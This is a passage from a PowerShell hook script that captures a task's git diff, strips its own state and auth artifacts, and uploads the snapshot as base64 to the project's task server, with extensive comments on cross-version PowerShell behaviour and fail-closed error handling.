                if ($diffText) { $lineCount = ([regex]::Matches($diffText, "`n")).Count + 1 }
                if ($lineCount -gt $maxLines) {
                    $parts = $diffText.Split("`n")
                    $diffText = (($parts[0..($maxLines - 2)]) -join "`n") + "`n" + $truncMarker
                }
            }

            $entries.Add(([pscustomobject][ordered]@{ path = $p; diff = $diffText }))
        }

        if ($entries.Count -eq 0) { return '[]' }
        # NOT ConvertTo-Json -AsArray: that parameter was added in PowerShell 6.2
        # and does not exist on Windows PowerShell 5.1, the shipping host. Each
        # entry is serialized on its own and the array is wrapped by hand, which
        # behaves identically on both hosts for 0, 1 and many entries.
        $parts = New-Object System.Collections.Generic.List[string]
        foreach ($e in $entries) { $parts.Add(($e | ConvertTo-Json -Depth 3 -Compress)) }
        return '[' + ($parts -join ',') + ']'
    } catch {
        return '[]'
    }
}

# Persist the snapshot.
#
# NOT Set-Content -Encoding UTF8: on Windows PowerShell 5.1 that writes a UTF-8
# BOM, and Invoke-ChangedFilesUpload base64s the file's raw bytes verbatim, so
# the BOM would ride onto the wire and fail the server's JSON decode on every
# native-Windows upload. This file has never been written from ps1 before, so
# the exposure is new; test 21bb pins it.
function Write-ChangedFilesSnapshot {
    param([string]$Json)
    # (D600) Not written means nothing to send: what a link of that name points at
    # is never read as the diff.
    $snapshotFile = Join-Path $ProjectDir '.stride-changed-files.json'
    if (-not (Write-StrideStateFile -Dest $snapshotFile -Text ($Json + "`n"))) {
        Remove-Item -LiteralPath $snapshotFile -Force -ErrorAction SilentlyContinue
    }
}

# (D277) Recover an HTTP status from a thrown web exception, on BOTH hosts.
#
# -SkipHttpErrorCheck used to keep non-2xx responses on the success path, but it
# is PowerShell 7.0+. stride-hook.sh execs powershell.exe — Windows PowerShell
# 5.1 — so on the shipping host that parameter did not bind, the call threw a
# ParameterBindingException, and the surrounding catch attributed it to a
# transport failure and recorded '000'. Every upload silently failed there, and
# the code looked right in every pwsh 7 test.
#
# Without the parameter both hosts THROW on a non-2xx, and both expose the
# status the same way: 5.1 raises System.Net.WebException whose .Response is an
# HttpWebResponse; 7 raises Microsoft.PowerShell.Commands.HttpResponseException
# whose .Response is an HttpResponseMessage. Both carry .StatusCode, so one
# expression covers both and no $PSVersionTable branch is needed. Measured on 7:
# a 409 arrives as HttpResponseException and recovers as 409.
#
# THE TRANSPORT CASE REACHES '000' BY A DIFFERENT ROUTE ON EACH HOST, and the
# inner catch is load-bearing rather than defensive padding — an earlier version
# of this comment claimed a refused connection simply yields a null .Response on
# both, which is wrong and would invite someone to delete the catch:
#
#   * 5.1 raises WebException, which HAS a .Response property, null when the
#     request never got an answer. The `$null -eq $r` branch is that host's.
#   * 7 raises System.Net.Http.HttpRequestException, which has NO .Response
#     property AT ALL. This script runs under Set-StrictMode -Version Latest, so
#     reading it raises PropertyNotFoundException — measured, not assumed — and
#     the catch is what turns that into '000'. Delete the catch and a refused
#     connection becomes an unhandled throw on the shipping path.
#
# Either way the answer is the discriminator the bash twin gets from
# `|| printf '000'`: an HTTP error yields its status, a transport failure
# yields '000'.
#
# Only .StatusCode is read. The body is never touched, logged or persisted — it
# can echo request content, which on this path is a base64 diff. On 7 the body
# is sitting one property away, in the ErrorRecord's .ErrorDetails.Message; this
# function never receives a path to it, and must not grow one.
function Get-WebExceptionStatus {
    param($ErrorRecord)
    try {
        $r = $ErrorRecord.Exception.Response
        if ($null -eq $r) { return '000' }
        return "$([int]$r.StatusCode)"
    } catch {
        # See above: on 7 this is the REFUSED-CONNECTION path, not an edge case.
        return '000'
    }
}

# (W2993) Should this completion send no diff at all? True only when the
# server said the task needs no review: TASK_NEEDS_REVIEW is "false" (or "0",
# in any case) in the env cache the claim response wrote, or in the server's
# hook env for this phase, which overrides the cache. An ABSENT or empty flag
# is NOT false: an older server never sends it, and treating that as "skip"
# would guess, so it uploads and the server's own discard rule decides. The
# flag is read only from that environment, never from task text. Mirror of
# stride-hook.sh's task_skips_diff_upload.
#
# -TaskId is the task being completed (the /complete URL's id). The cache holds
# ONE last-write-wins TASK_NEEDS_REVIEW, written beside TASK_ID by the same
# claim, so after a nested claim or a stale one (D127) the flag may be another
# task's. The skip is honoured only when the cache's TASK_ID is that task;
# otherwise this returns $false ("upload"), the safe default.
function Test-TaskSkipsDiffUpload {
    param([string]$TaskId)
    $v = [System.Environment]::GetEnvironmentVariable('TASK_NEEDS_REVIEW', 'Process')
    if (-not $v) { return $false }
    $cacheTask = [System.Environment]::GetEnvironmentVariable('TASK_ID', 'Process')
    if (-not $TaskId -or $cacheTask -ne $TaskId) { return $false }
    # Blanks and single quotes are stripped from both ends only, never from the
    # middle - the same set the bash twin strips ([[:space:]] plus '). A cache
    # written before D280 may still carry the value in single quotes.
    $v = $v.Trim([char[]]@(' ', "`t", "`n", "`r", "`v", "`f", "'"))
    return ($v -eq 'false' -or $v -eq '0')
}

# PUT the on-disk snapshot to /api/tasks/<id>/changed_files as the
# transport-encoded envelope {"changed_files":{"encoding":"base64",
# "data":"<b64>"}} so an edge request filter does not misread a unified code
# diff as an attack and drop the upload (D61). The raw file bytes are
# encoded directly so the wire body carries no recognizable source text.
# Returns the HTTP status code as a string ('000' on transport failure),
# warns on stderr for non-2xx, and never throws. (W2993) Deletes the snapshot
# file after a 2xx and keeps it otherwise. Mirror of stride-hook.sh's
# upload_changed_files_snapshot (W1094) — shared by Invoke-FinalizeAfterDoing
# and the before_review self-heal. (D290) The mirror is partial by design, and
# saying so here stops the next reader inferring cover that does not exist: the
# transport, the '000' fallback and the non-2xx warning match the bash twin
# line for line, but the defensive filter block below has NO bash counterpart.
# stride-hook.sh uploads the on-disk snapshot verbatim and relies wholly on its
# capture-side exclusion (stride-hook.sh: the `.stride_auth.md` case arm in the
# candidate loop), so it has no recovering catch that could fail open — the
# D290 shape is ps1-only.
function Invoke-ChangedFilesUpload {
    param([string]$TaskId, [string]$ApiBase, [string]$Token)
    $snapshotPath = Join-Path $ProjectDir '.stride-changed-files.json'
    $httpCode = '000'
    # (D290) Set by the filter's catch when the raw snapshot cannot be proven
    # free of a hard-excluded artifact. Leaving $httpCode at '000' routes the
    # refusal through the existing non-2xx warning below rather than inventing
    # a second reporting path.
    $refuseUpload = $false
    try {
        $bytes = [System.IO.File]::ReadAllBytes($snapshotPath)
        # D67: defensively strip the hook's OWN root artifacts from the snapshot
        # before upload. The bash capture already excludes them, but this ps1
        # may PUT a snapshot produced by an older/unfiltered capture or one that
        # was committed into the repo. Match only the exact repo-root paths — a
        # same-named file in a subdirectory has a path prefix and is kept. Only
        # re-encode when an artifact was actually dropped, so an already-clean
        # snapshot uploads byte-for-byte as before; an unparseable snapshot
        # falls through to the raw bytes unchanged.
        try {
            $entries = @([System.Text.Encoding]::UTF8.GetString($bytes) | ConvertFrom-Json)
            # (W1457) Hard name exclusions (.stride.md, .stride_auth.md — the
            # auth file must NEVER be uploaded — and the baseline artifact),
            # plus the claim-time dirty-baseline exclusion: entries whose path
            # was already dirty at claim AND whose file is hash-identical now
            # are pre-existing unrelated edits, not task work. Hash mismatch,
            # deletion, or unhashable -> keep (include when in doubt).
            $dirtyBaseline = Read-DirtyBaseline
            # (D142) Paths that differ between TASK_BASE_REF and HEAD are
            # COMMITTED task work — the task's auto-commit contains them, so
            # the baseline filter below must never drop them (D137 silently
            # lost 4 tracked edits and an untracked migration whose content
            # matched their claim-time hashes after the auto-commit).
            # (D226) Prefer the base recorded by THIS task's own claim. The
            # shared TASK_BASE_REF is the nested task's after a nested claim,
            # and feeding a foreign range to the override below misfires in
            # BOTH directions — real task work that was dirty at claim gets
            # dropped (the D137 loss D142 exists to prevent), and foreign
            # paths get retained. This script builds no snapshot, but it does
            # read the base, so the read needs the same per-task selection the
            # bash twin applies.
            # (W2100) Routed through the shared resolver so the read half and
            # the build half cannot drift apart on which base belongs to this
            # task. -Quiet because the build already printed any refusal; a
            # refused base simply yields no committed-range override, which
            # errs toward KEEPING entries — the safe direction.
            $committedRange = @()
            $sel = Resolve-TaskSnapshotBase -TaskId $TaskId -Quiet
            $cfBase = ''
            if (-not $sel.Refused) { $cfBase = $sel.Base }
            # (W2100) Second layer, matching what the build half already does
            # before every use of its base: prove the value resolves to a real
            # revision before handing it to git. A base ref cannot be protected
            # by `--` because it is a revision, not a pathspec, so an
            # option-shaped value would otherwise be parsed as an option here —
            # and `--output=` writes to its target during option parsing.
            # Resolve-TaskSnapshotBase already rejects the shape; this makes the
            # sink safe on its own terms rather than relying on its producer.
            if ($cfBase) {
                & git -C $ProjectDir rev-parse --verify --quiet $cfBase 2>$null | Out-Null
                if ($LASTEXITCODE -ne 0) { $cfBase = '' }
            }
            if ($cfBase) {
                try {
                    $committedRange = @(& git -C $ProjectDir diff --name-only $cfBase HEAD 2>$null)
                    if ($LASTEXITCODE -ne 0) { $committedRange = @() }
                } catch {
                    $committedRange = @()
                }
            }
            $hardExcluded = Get-ChangedFilesHardExcludedNames
            $filtered = @($entries | Where-Object {
                # (D290) The same list the catch re-checks against. The property
                # access stays exactly where it was: under StrictMode an entry
                # carrying no `path` still throws right here, and the catch now
                # answers that throw by refusing rather than by widening.
                if ($hardExcluded -contains $_.path) { return $false }
                # (W1609) Hard-exclude the whole root .stride/ state directory
                # (orchestrator marker, the .last-api-response.json capture) —
                # mirrors stride-hook.sh's `$0 !~ /^\.stride\//`.
                if ($_.path -match '^\.stride/') { return $false }
                if ($_.path -match '(^|/)\.stride_auth\.md\z') { return $false }
                if ($dirtyBaseline -and $dirtyBaseline.ContainsKey($_.path)) {
                    # (D142) Committed-range override: a path the task's
                    # commits contain is task work by definition — never
                    # baseline-excluded.
                    if ($committedRange -contains $_.path) { return $true }
                    $blHash = $dirtyBaseline[$_.path]
                    if ($blHash -eq 'unhashable') { return $true }
                    $full = Join-Path $ProjectDir $_.path
                    if (Test-Path -LiteralPath $full -PathType Leaf) {
                        $curHash = (& git -C $ProjectDir hash-object -- $_.path 2>$null | Out-String).Trim()
                        if ($LASTEXITCODE -ne 0 -or -not $curHash) { return $true }
                    } else {
                        $curHash = 'absent'
                    }
                    return ($curHash -ne $blHash)
                }
                return $true
            })
            if ($filtered.Count -ne $entries.Count) {
                # (W2100) Serialize each entry and wrap the array BY HAND.
                # ConvertTo-Json -AsArray was added in PowerShell 6.2 and does
                # not exist on Windows PowerShell 5.1, the shipping host — there
                # it threw a ParameterBindingException that the catch below
                # swallowed as "not parseable", falling back to uploading the
                # RAW bytes. That is a fail-OPEN: exactly when the filter had
                # something to drop, the unfiltered snapshot went up instead,
                # including .stride_auth.md, which the comment above says must
                # never be uploaded. Hand-wrapping behaves identically on both
                # hosts for 0, 1 and many entries.
                #
                # 7e2 pins the FILTER, not this 5.1 incompatibility: on pwsh 7 —
                # the only host the suite runs on — the hand-wrapped and
                # -AsArray forms are byte-identical, so 7e2 would pass either
                # way, and the static gate checks cmdlet NAMES, never parameters.
                # The 5.1 binding failure is therefore unpinned here by
                # construction. D277 supplied the parameter-aware check this
                # comment used to forward-reference: test group 30 walks the AST
                # of every shipped ps1 and fails on a 7-only parameter by name,
                # -AsArray included, so a reintroduction here is caught on any
                # host. Say that rather than letting the test name imply cover
                # the test itself does not give.
                if ($filtered.Count -eq 0) {
                    $filteredJson = '[]'
                } else {
                    $filteredParts = New-Object System.Collections.Generic.List[string]
                    foreach ($fe in $filtered) { $filteredParts.Add(($fe | ConvertTo-Json -Depth 10 -Compress)) }
                    $filteredJson = '[' + ($filteredParts -join ',') + ']'
                }
                $bytes = [System.Text.Encoding]::UTF8.GetBytes($filteredJson)
            }
        } catch {
            # Snapshot not parseable as the expected array — keep the raw bytes.
            #
            # (D290) But prove that is safe first. This catch spans the WHOLE
            # filter, so it also swallows a throw raised INSIDE it — under
            # Set-StrictMode -Version Latest an entry carrying no `path`
            # property throws at the comparison above — and "recovering" with
            # the raw bytes then uploads precisely what the filter existed to
            # strip. That is a fail-OPEN, and the same shape W2100 closed for
            # its one named cause (ConvertTo-Json -AsArray on 5.1) while leaving
            # the shape itself in place. The capture half of this file,
            # Build-ChangedFilesSnapshot, already fails CLOSED with '[]', so the
            # two halves disagreed about which direction is safe; this makes
            # them agree.
            #
            # Re-run only the CHEAP exact-name check, against the undecoded
            # text, and REFUSE the PUT when a hard-excluded artifact appears in
            # a `path` position. The refusal is reported by the existing non-2xx
            # warning path below, not by a new one. This is a deliberate
            # behaviour change and a narrow one: an unparseable snapshot that
            # names none of those artifacts still uploads raw, exactly as
            # before, which is the case the raw-bytes path is genuinely for.
            $rawText = $null
            try { $rawText = [System.Text.Encoding]::UTF8.GetString($bytes) } catch { $rawText = $null }
            if ($null -eq $rawText) {
                # A decode that fails leaves nothing to prove the snapshot clean
                # WITH, so it refuses. Defaulting to '' here would match no name
                # and upload the raw bytes — an inner catch quietly converting a
                # fail-closed outcome into the fail-open one this change exists
                # to invert. Unreachable in practice (this UTF8 encoder
                # substitutes rather than throwing, and $bytes is non-null by
                # the time we are here), which is exactly why it must not be
                # written the unsafe way and left to be inherited later.
                $refuseUpload = $true
            } elseif (Test-ChangedFilesTextNamesHardExcluded -Text $rawText) {
                $refuseUpload = $true
            }
            if ($refuseUpload) {
                # Name the artifact CLASS, never the entry or its contents — a
                # refusal message must not become the disclosure it prevented.
                [Console]::Error.WriteLine(
                    "stride-hook: changed_files upload REFUSED for task $TaskId - the snapshot filter failed and the raw snapshot names a hard-excluded artifact")
            }
        }
        if (-not $refuseUpload) {
            $b64 = [System.Convert]::ToBase64String($bytes)
            $body = @{ changed_files = @{ encoding = 'base64'; data = $b64 } } |
                ConvertTo-Json -Depth 5 -Compress
            # (D277) No -SkipHttpErrorCheck: it is 7.0+ and did not bind on the
            # shipping 5.1 host, where the ParameterBindingException was then
            # misread as a transport failure. A non-2xx now throws on both hosts
            # and the status is recovered from the exception.
            # (D599) No redirect is followed: Windows PowerShell 5.1 would send
            # the token on to wherever the redirect points.
            $resp = Invoke-WebRequest `
                -Uri "$ApiBase/api/tasks/$TaskId/changed_files" `
                -Method Put `
                -Body $body `
                -ContentType 'application/json' `
                -Headers @{ Authorization = "Bearer $Token" } `
                -UseBasicParsing -TimeoutSec 30 -MaximumRedirection 0 -ErrorAction Stop
            $httpCode = "$([int]$resp.StatusCode)"
        }
    } catch {
        # An HTTP error carries a response and yields its real code; a genuine
        # transport failure (refused, DNS, timeout) has none and yields '000',
        # matching the bash twin's `|| printf '000'`.
        $httpCode = Get-WebExceptionStatus -ErrorRecord $_
    }
    # Surface a failed upload instead of dropping it silently. The diff is
    # non-fatal to completion, so we warn rather than abort.
    if ($httpCode -notmatch '^2') {
        [Console]::Error.WriteLine(
            "stride-hook: changed_files upload failed (HTTP $httpCode) for task $TaskId")
    } else {
        # (W2993) A 2xx means the server holds the diff, so the local copy in
        # the working tree has done its job and is removed. Any other outcome
        # ('000', a refused upload, a non-2xx) keeps it for the retry.
        Remove-Item -LiteralPath $snapshotPath -Force -ErrorAction SilentlyContinue
    }
    return $httpCode
}

# Record the outcome of a changed_files PUT attempt (W1094) so the
# before_review self-heal can verify it on a fresh timeout budget. Task id
# and HTTP code ONLY — never the URL or bearer token (the file lives
# untracked in the project root alongside the other .stride artifacts).
function Write-DiffUploadState {
    param([string]$TaskId, [string]$HttpCode, [string]$Base, [string]$Narrowed)
    try {
        # (W2103/D273) base= and narrowed= complete the state the bash twin
        # writes. The narrowing REPLAY prefers the per-task TASK_NARROWED_
        # record over this line - the state file holds one task at a time and is
        # truncated on every write, so an interleaved completion erases it
        # exactly when it is needed - but writing it closes the recorded
        # divergence and gives the resolver its documented second source for the
        # case where a claim rebuilt the cache between capture and retry.
        # REFUSE a value that cannot survive the file's one-line-per-field
        # shape, exactly as Set-TaskRecord refuses one for the cache. This file
        # is newline-delimited and its reader is FIRST-MATCH-WINS, so a base
        # carrying an embedded LF writes an extra physical line - and an
        # injected `narrowed=` would sit AHEAD of the genuine one and win,
        # steering the self-heal's replayed verdict. The base is only gated on
        # a leading dash upstream, and this file already documents that a
        # repository shipping a .stride-env-cache supplies that value, so it is
        # not trusted to be SHA-shaped here.
        #
        # Refusing the LINE rather than sanitising the value: a truncated or
        # rewritten base is a wrong answer presented as a right one, where an
        # absent line means "not recorded" and the reader already handles it.
        $lines = "task_id=$TaskId`nhttp_code=$HttpCode"
        if ($Base -and $Base -notmatch "[\r\n\0]") { $lines = $lines + "`nbase=$Base" }
        if ($Narrowed -and $Narrowed -notmatch "[\r\n\0]") { $lines = $lines + "`nnarrowed=$Narrowed" }
        # NOT Set-Content -Encoding UTF8, on the same grounds as
        # Write-ChangedFilesSnapshot above: on Windows PowerShell 5.1 - THE
        # SHIPPING HOST - that writes a UTF-8 BOM and terminates lines with CRLF.
        # BOTH break the bash twin, which reads this file with `grep '^task_id='`
        # and friends: a BOM makes the identity line unmatchable, so bash
        # discards the whole file including the base= and narrowed= this task
        # persists, and a CR-suffixed value turns bash's `case yes)` into a
        # miss. This function's own comments claim the record survives for a
        # LATER BASH RETRY on a shared checkout; with Set-Content that claim was
        # false on the only host where it matters.
        #
        # 25k2 ASSERTS THE BYTES, and it is a live assertion, not a gesture:
        # spelling the encoder UTF8Encoding($true) or the separators `r`n turns
        # it red on pwsh 7 as readily as on 5.1. What it cannot discriminate on
        # macOS is the ONE mutation of reverting to Set-Content, which is
        # BOM-free and LF here and neither on 5.1 - and it catches even that on
        # any Windows host. An earlier version of this comment called the whole
        # assertion inert, which talked a working guard down into a dead one.
        $null = Write-StrideStateFile -Dest (Join-Path $ProjectDir '.stride-diff-upload-state') -Text ($lines + "`n")
    } catch {
        # Best-effort: a failed state write must never block the hook.
    }
}

# (D127) Resolve the authoritative task id for the CURRENT completion from the
# /complete or /mark_reviewed URL in the command, independent of the env cache.
# Mirror of stride-hook.sh's task_id_from_command. Those URLs always carry
# /api/tasks/<id>/<action>, so the changed_files upload targets the task the
# agent is actually completing even when a hidden claim left a STALE TASK_ID in
# the env cache — the confirmed empty-changed_files root cause (G321/D126: the
# diff was PUT to the previous task). Returns '' for the claim path (whose URL
# has no id); callers fall back to the env-cache TASK_ID then.
# (D220) Shares the ONE parser with routing, so an id can never be scraped out of
# a command that did not actually issue the request — the `echo` that drove a
# live changed_files PUT against task 999999999 went through this path.
function Get-TaskIdFromCommand {
    param([string]$CommandText)
    return (Get-StrideRoute -Phase '' -CommandText $CommandText).TaskId
}

# Fire-and-forget upload of the per-file diff snapshot to the Stride server.
# Mirror of stride-hook.sh's finalize_after_doing PUT path. The URL and token
# come from .stride_auth.md only (Read-HeartbeatAuth), never from the agent's
# command (D599).
# Silently no-ops if any prerequisite is missing (snapshot file, URL, token,
# TASK_ID) so behavior degrades to the legacy on-disk-only snapshot.
function Invoke-FinalizeAfterDoing {
    if ($HookName -ne 'after_doing') { return }

    # (D127) Target the task id from the /complete URL, not the env cache, so a
    # stale TASK_ID from a hidden claim response cannot route the diff to the
    # wrong task. Fall back to the env-cache TASK_ID only if the URL carries no id.
    # Resolved BEFORE the base choice because the base now depends on which task
    # is completing — the same ordering the bash twin uses.
    $taskId = Get-TaskIdFromCommand -CommandText $Command
    if (-not $taskId) { $taskId = [System.Environment]::GetEnvironmentVariable('TASK_ID', 'Process') }

    # (W2993) A task that needs no review sends no diff: no base resolution,
    # no capture, no snapshot file, no PUT and no upload-state record. The
    # attribution records below (owned set, head ref) still run, because an
    # outer task completing later subtracts this window using them and they
    # carry no diff.
    $skipDiff = Test-TaskSkipsDiffUpload -TaskId $taskId

    # (W2100) BUILD the snapshot. Previously this function returned early when
    # the file was absent, which on native Windows was always — nothing else was
    # ever going to write it. The build runs BEFORE the URL/token preconditions
    # so a snapshot lands on disk even when no upload is possible.
    if (-not $skipDiff -and -not $script:SnapBaseResolvedDone) {
        $sel = Resolve-TaskSnapshotBase -TaskId $taskId
        if ($sel.Refused) {
            $script:SnapBaseRefused = $true
            $script:SnapBaseResolved = ''
        } else {
            $script:SnapBaseRefused = $false
            $script:SnapBaseResolved = Resolve-SnapshotBaseTrust -Base $sel.Base
        }
        # (W2102) Compute the attributed ranges ONCE, here, alongside the base -
        # bash does the same inside its SNAP_BASE_RESOLVED_DONE block, so BOTH
        # the pre-loop and post-loop captures use the PRE-LOOP classification.
        # Computing them per call instead would classify the second capture
        # against post-loop HEAD and against a window that closed during
        # after_doing. The outcome happens not to differ today, but this task's
        # point is mirroring the reference, and it also pays for a second full
        # classification per completion.
        $script:SnapOwnRanges = ''
        if (-not $script:SnapBaseRefused) {
            try { $script:SnapOwnRanges = Get-AttributedCommitRange -OwnBase $script:SnapBaseResolved -SelfTaskId $taskId }
            catch { $script:SnapOwnRanges = '' }
        }
        $script:SnapBaseResolvedDone = $true
    }
    # Sweep any capture temp orphaned by a previous run's hard kill. The
    # after_doing budget is a real kill, and a finally block does not survive
    # one, so an orphan holds one file's unified diff until something removes
    # it. It can never be uploaded (the ^\.stride/ rule excludes it), but a
    # project whose gate does `git add -A` would otherwise commit it.
    try {
        $sweepDir = Get-StrideDir
        if (Test-Path -LiteralPath $sweepDir -PathType Container) {
            # Age-gated: only sweep temps older than the after_doing budget.
            # An unconditional sweep would delete a temp a CONCURRENT hook in
            # this same project has open — on POSIX the unlink succeeds while
            # git keeps writing to the unlinked inode, so that run's Test-Path
            # fails and its diff body silently becomes an empty string. That is
            # the silent-loss shape this task exists to end, so the sweep must
            # not create it while cleaning up after it.
            $sweepCutoff = (Get-Date).ToUniversalTime().AddMinutes(-15)
            Get-ChildItem -LiteralPath $sweepDir -Filter 'capture.*' -File -ErrorAction SilentlyContinue |
                Where-Object { $_.LastWriteTimeUtc -lt $sweepCutoff } |
                ForEach-Object { Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue }
        }
    } catch { }

    # (W2102/D255) Record what THIS task's own after_doing loop authored - once
    # per completion, and only when the section actually ran (the empty-section
    # plugin-mode path never sets the flag, so it records nothing and stays
    # byte-identical). '' is recorded DELIBERATELY: "ran and authored nothing"
    # is a fact, distinct from no-record. Written BEFORE the capture so the
    # before_review self-heal on this same completion reads the fresh record,
    # and gated on SnapOwnedRecorded so the early pre-loop call can never
    # consume a stale record from a previous completion of this id.
    if ($script:SnapOwnedLoopRan -and -not $script:SnapOwnedRecorded -and $taskId) {
        $script:SnapOwnedSet = Get-OwnedCommitSet -H0 $script:SnapOwnedH0 -H1 $script:SnapOwnedH1
        $null = Set-TaskOwnedRecord -TaskId $taskId -Value $script:SnapOwnedSet
        $script:SnapOwnedRecorded = $true
    }
    # (W2993) The no-review exit. A snapshot left by an earlier attempt is
    # removed too, so nothing in the working tree still holds this diff.
    if ($skipDiff) {
        Remove-Item -LiteralPath (Join-Path $ProjectDir '.stride-changed-files.json') -Force -ErrorAction SilentlyContinue
        if ($taskId) { $null = Set-TaskHeadRefRecord -TaskId $taskId }
        return
    }
    # (W2102/D273) Stamp the SAFE default BEFORE the capture runs, not just the
    # real verdict after it - the same write-before-capture guarantee the owned
    # record takes above, and for the same reason. Without it a completion
    # killed inside the capture (exactly what the self-heal exists for) can
    # leave a PREVIOUS window's `yes` on record for the retry to replay,
    # narrowing a window whose verdict was never computed.
    $narrowed = 'no'
    if ($taskId) { $null = Set-TaskNarrowedRecord -TaskId $taskId -Value $narrowed }

    $snapshot = '[]'
    if (-not $script:SnapBaseRefused) {
        # (W2102/D236+D244+D256) The attributed ranges for THIS task, computed
        # once above with the base and reused by both captures, as bash does.
        $capRanges = $script:SnapOwnRanges
        # (D255/D271) When this completion's own loop authored commits, its
        # committed contribution is exactly that delta plus the working tree,
        # and commits in base..H0 - an outer task's mid-window work, or this
        # task's own pre-hook manual commits - fall out. That trade is safe ONLY
        # while some OTHER window is still open, because a nested task's dropped
        # commits fall back into the enclosing task's later snapshot: the
        # documented over-report.
        #
        # An OUTERMOST task has no absorber, and the same narrowing silently
        # UNDER-reported its own manual mid-task commits. So with no other open
        # window the owned range is UNIONED with the attributed ranges instead
        # of replacing them: the ranges were computed before the loop ran, so
        # the loop's own commits are in none of them and are no longer
        # uncommitted by capture time - replacing would trade losing the manual
        # commits for losing the sweep's.
        if ($script:SnapOwnedRecorded -and $script:SnapOwnedSet -and
            $script:SnapOwnedSet -ne $script:StrideOwnedOverflow) {
            $ownedRange = Convert-OwnedSetToRange -Set $script:SnapOwnedSet
            if ($ownedRange) {
                if (Test-AnotherOpenWindowExists -SelfTaskId $taskId) {
                    $capRanges = $ownedRange
                    $narrowed = 'yes'
                } elseif ($capRanges) {
                    # No sentinel exclusion here, matching bash exactly.
                    # Expand-OwnRanges SKIPS a sentinel line, so appending a
                    # real range to it expands to just that range - which is
                    # bash's behaviour. Excluding the sentinel instead would
                    # emit an EMPTY snapshot where bash emits the loop's own
                    # commits: the one direction this design forbids, a
                    # narrower snapshot. Effectively unreachable (the sentinel
                    # needs every commit covered, and the loop's own commits are
                    # the newest so no other window's head can cover them) - but
                    # "unreachable" is not a reason to diverge from the twin.
                    $capRanges = $capRanges.TrimEnd("`n") + "`n" + $ownedRange
                }
            }
        }
        try { $snapshot = Build-ChangedFilesSnapshot -Base $script:SnapBaseResolved -OwnRanges $capRanges }
        catch { $snapshot = '[]' }
    }
    Write-ChangedFilesSnapshot -Json $snapshot

    # (W2102/D236) Stamp where THIS task's commits stop, so an outer task
    # completing later can subtract this window. Written AFTER the capture so
    # it records the HEAD the snapshot was actually taken against.
    if ($taskId) { $null = Set-TaskHeadRefRecord -TaskId $taskId }
    # (W2102/D273) Stamp the verdict this capture reached, next to the head it
    # was taken against and BEFORE any PUT is attempted.
    if ($taskId) { $null = Set-TaskNarrowedRecord -TaskId $taskId -Value $narrowed }

    $auth = Read-HeartbeatAuth
    $apiBase = $auth.Url
    $token = $auth.Token
    if (-not $apiBase -or -not $token -or -not $taskId) { return }

    $httpCode = Invoke-ChangedFilesUpload -TaskId $taskId -ApiBase $apiBase -Token $token
    # (W1094) Record the outcome after EVERY PUT attempt so the before_review
    # self-heal can verify it on a fresh timeout budget. A skipped PUT
    # (missing preconditions) deliberately writes nothing: missing state
    # means "no healthy upload on record" and the retry re-checks the same
    # preconditions itself.
    Write-DiffUploadState -TaskId $taskId -HttpCode $httpCode `
        -Base $script:SnapBaseResolved -Narrowed $narrowed
}

# (D142) Rewrite TASK_BASE_REF — and re-record the dirty baseline — AFTER the
# ## before_doing section has run. Mirror of stride-hook.sh's
# finalize_before_doing: the section's `git pull` moves HEAD, so a base
# captured before it anchors the after_doing diff at the PRE-pull commit and
# the snapshot spans another clone's pulled work (the D132/W1678 incident).
# Called from the main flow right after Invoke-StrideSection returns for the
# before_doing route, regardless of the section's exit code (the claim
# already succeeded — PostToolUse cannot veto it). Skips silently when HEAD
# is unresolvable (not a git repo) — the pre-section strip already removed
# any inherited TASK_BASE_REF in that case.
# (D226/W2100) PARITY NOTE. Read this before assuming either script does what
# the other does. An earlier version claimed this script had "no read half to
# fix"; a later one claimed there was "no diff built on this side to refuse".
# Each was true when written and false within a release. This is the current
# division, and it is a list, not a blanket claim.
#   WRITE half — a nested claim overwriting the shared TASK_BASE_REF happens
#     identically to the bash twin, and is mirrored below.
#   READ half — Invoke-ChangedFilesUpload reads TASK_BASE_REF to drive D142's
#     committed-range override, preferring this task's own per-task record.
#   BUILD half — (W2100) this script now BUILDS the snapshot instead of only
#     uploading one it assumed someone else had written.
#     Build-ChangedFilesSnapshot mirrors stride-hook.sh's capture_changed_files,
#     Expand-OwnRanges mirrors expand_own_ranges, and Invoke-FinalizeAfterDoing
#     writes the result to .stride-changed-files.json before the PUT. Before
#     W2100 a NATIVE Windows run produced NO snapshot at all, silently:
#     stride-hook.sh execs this script and exits, so nothing else was ever
#     going to write one.
#   REFUSAL — now has a subject, so it is ported. Resolve-TaskSnapshotBase
#     mirrors select_task_snapshot_base including BOTH refusals (a shared base
#     stamped by another task; an unproven base with no per-task record), and a
#     refusal writes '[]' rather than another task's diff.
#   TRUST GUARD — Resolve-SnapshotBaseTrust mirrors resolve_snapshot_base's
#     D142 rules (empty/unresolvable, not an ancestor of HEAD, older than the
#     task branch point), with TASK_BASE_REF_TRUSTED exempting rule 3.
#   ONE DELIBERATE DIVERGENCE, in this side's favour — Get-NumstatBinarySet
#     reads `--numstat -z` and takes the rename DESTINATION. Plain --numstat
#     prints a COMPACTED path for a rename ("a/{ => b}/f") that matches no path
#     --name-only emits, so the bash twin cannot flag a renamed BINARY and
#     captures "Binary files ... differ" as its diff body instead. Pinned by
#     test 21aa.
# NOT PORTED, deliberately, and what it costs:
#   * (D277) THE UPLOAD ITSELF IS NOW UNBLOCKED ON 5.1, and this entry moved out
#     of NOT PORTED rather than being deleted, so the history of the claim stays
#     readable. It used to say: Invoke-ChangedFilesUpload calls
#     Invoke-WebRequest -SkipHttpErrorCheck, which is PowerShell 7.0+, so on
#     Windows PowerShell 5.1 parameter binding fails BEFORE the request is
#     issued and the PUT never happens — recorded as '000', indistinguishable
#     from a refused connection; W2100 made a native-Windows run WRITE a
#     snapshot without making it UPLOAD one. D277 removed the parameter from
#     both call sites, so a non-2xx now throws on either host and
#     Get-WebExceptionStatus recovers the real code, with a transport failure
#     still yielding '000'. Test group 30 in test-stride-hook.ps1 is the
#     regression cover: an AST walk checking each command's named parameters
#     against a per-cmdlet DENYLIST, alias-resolved. A denylist is by definition
#     incomplete — it catches what someone has learned to list, which is more
#     than the name-only gate sees but is not "the whole class", and an earlier
#     draft of this very comment said it was. Still NOT claimed: nobody has ever EXECUTED this file under
#     powershell.exe (D237), so this is a removed blocker, not a verified 5.1
#     run. Say that plainly rather than letting "the upload is unblocked" read
#     as end-to-end parity — that over-claim is the exact shape this comment
#     keeps having to correct.
#   * (W2102) THE NARROWING ORCHESTRATION IS NOW PORTED, and this entry moved
#     out of NOT PORTED rather than being deleted, so the history of the claim
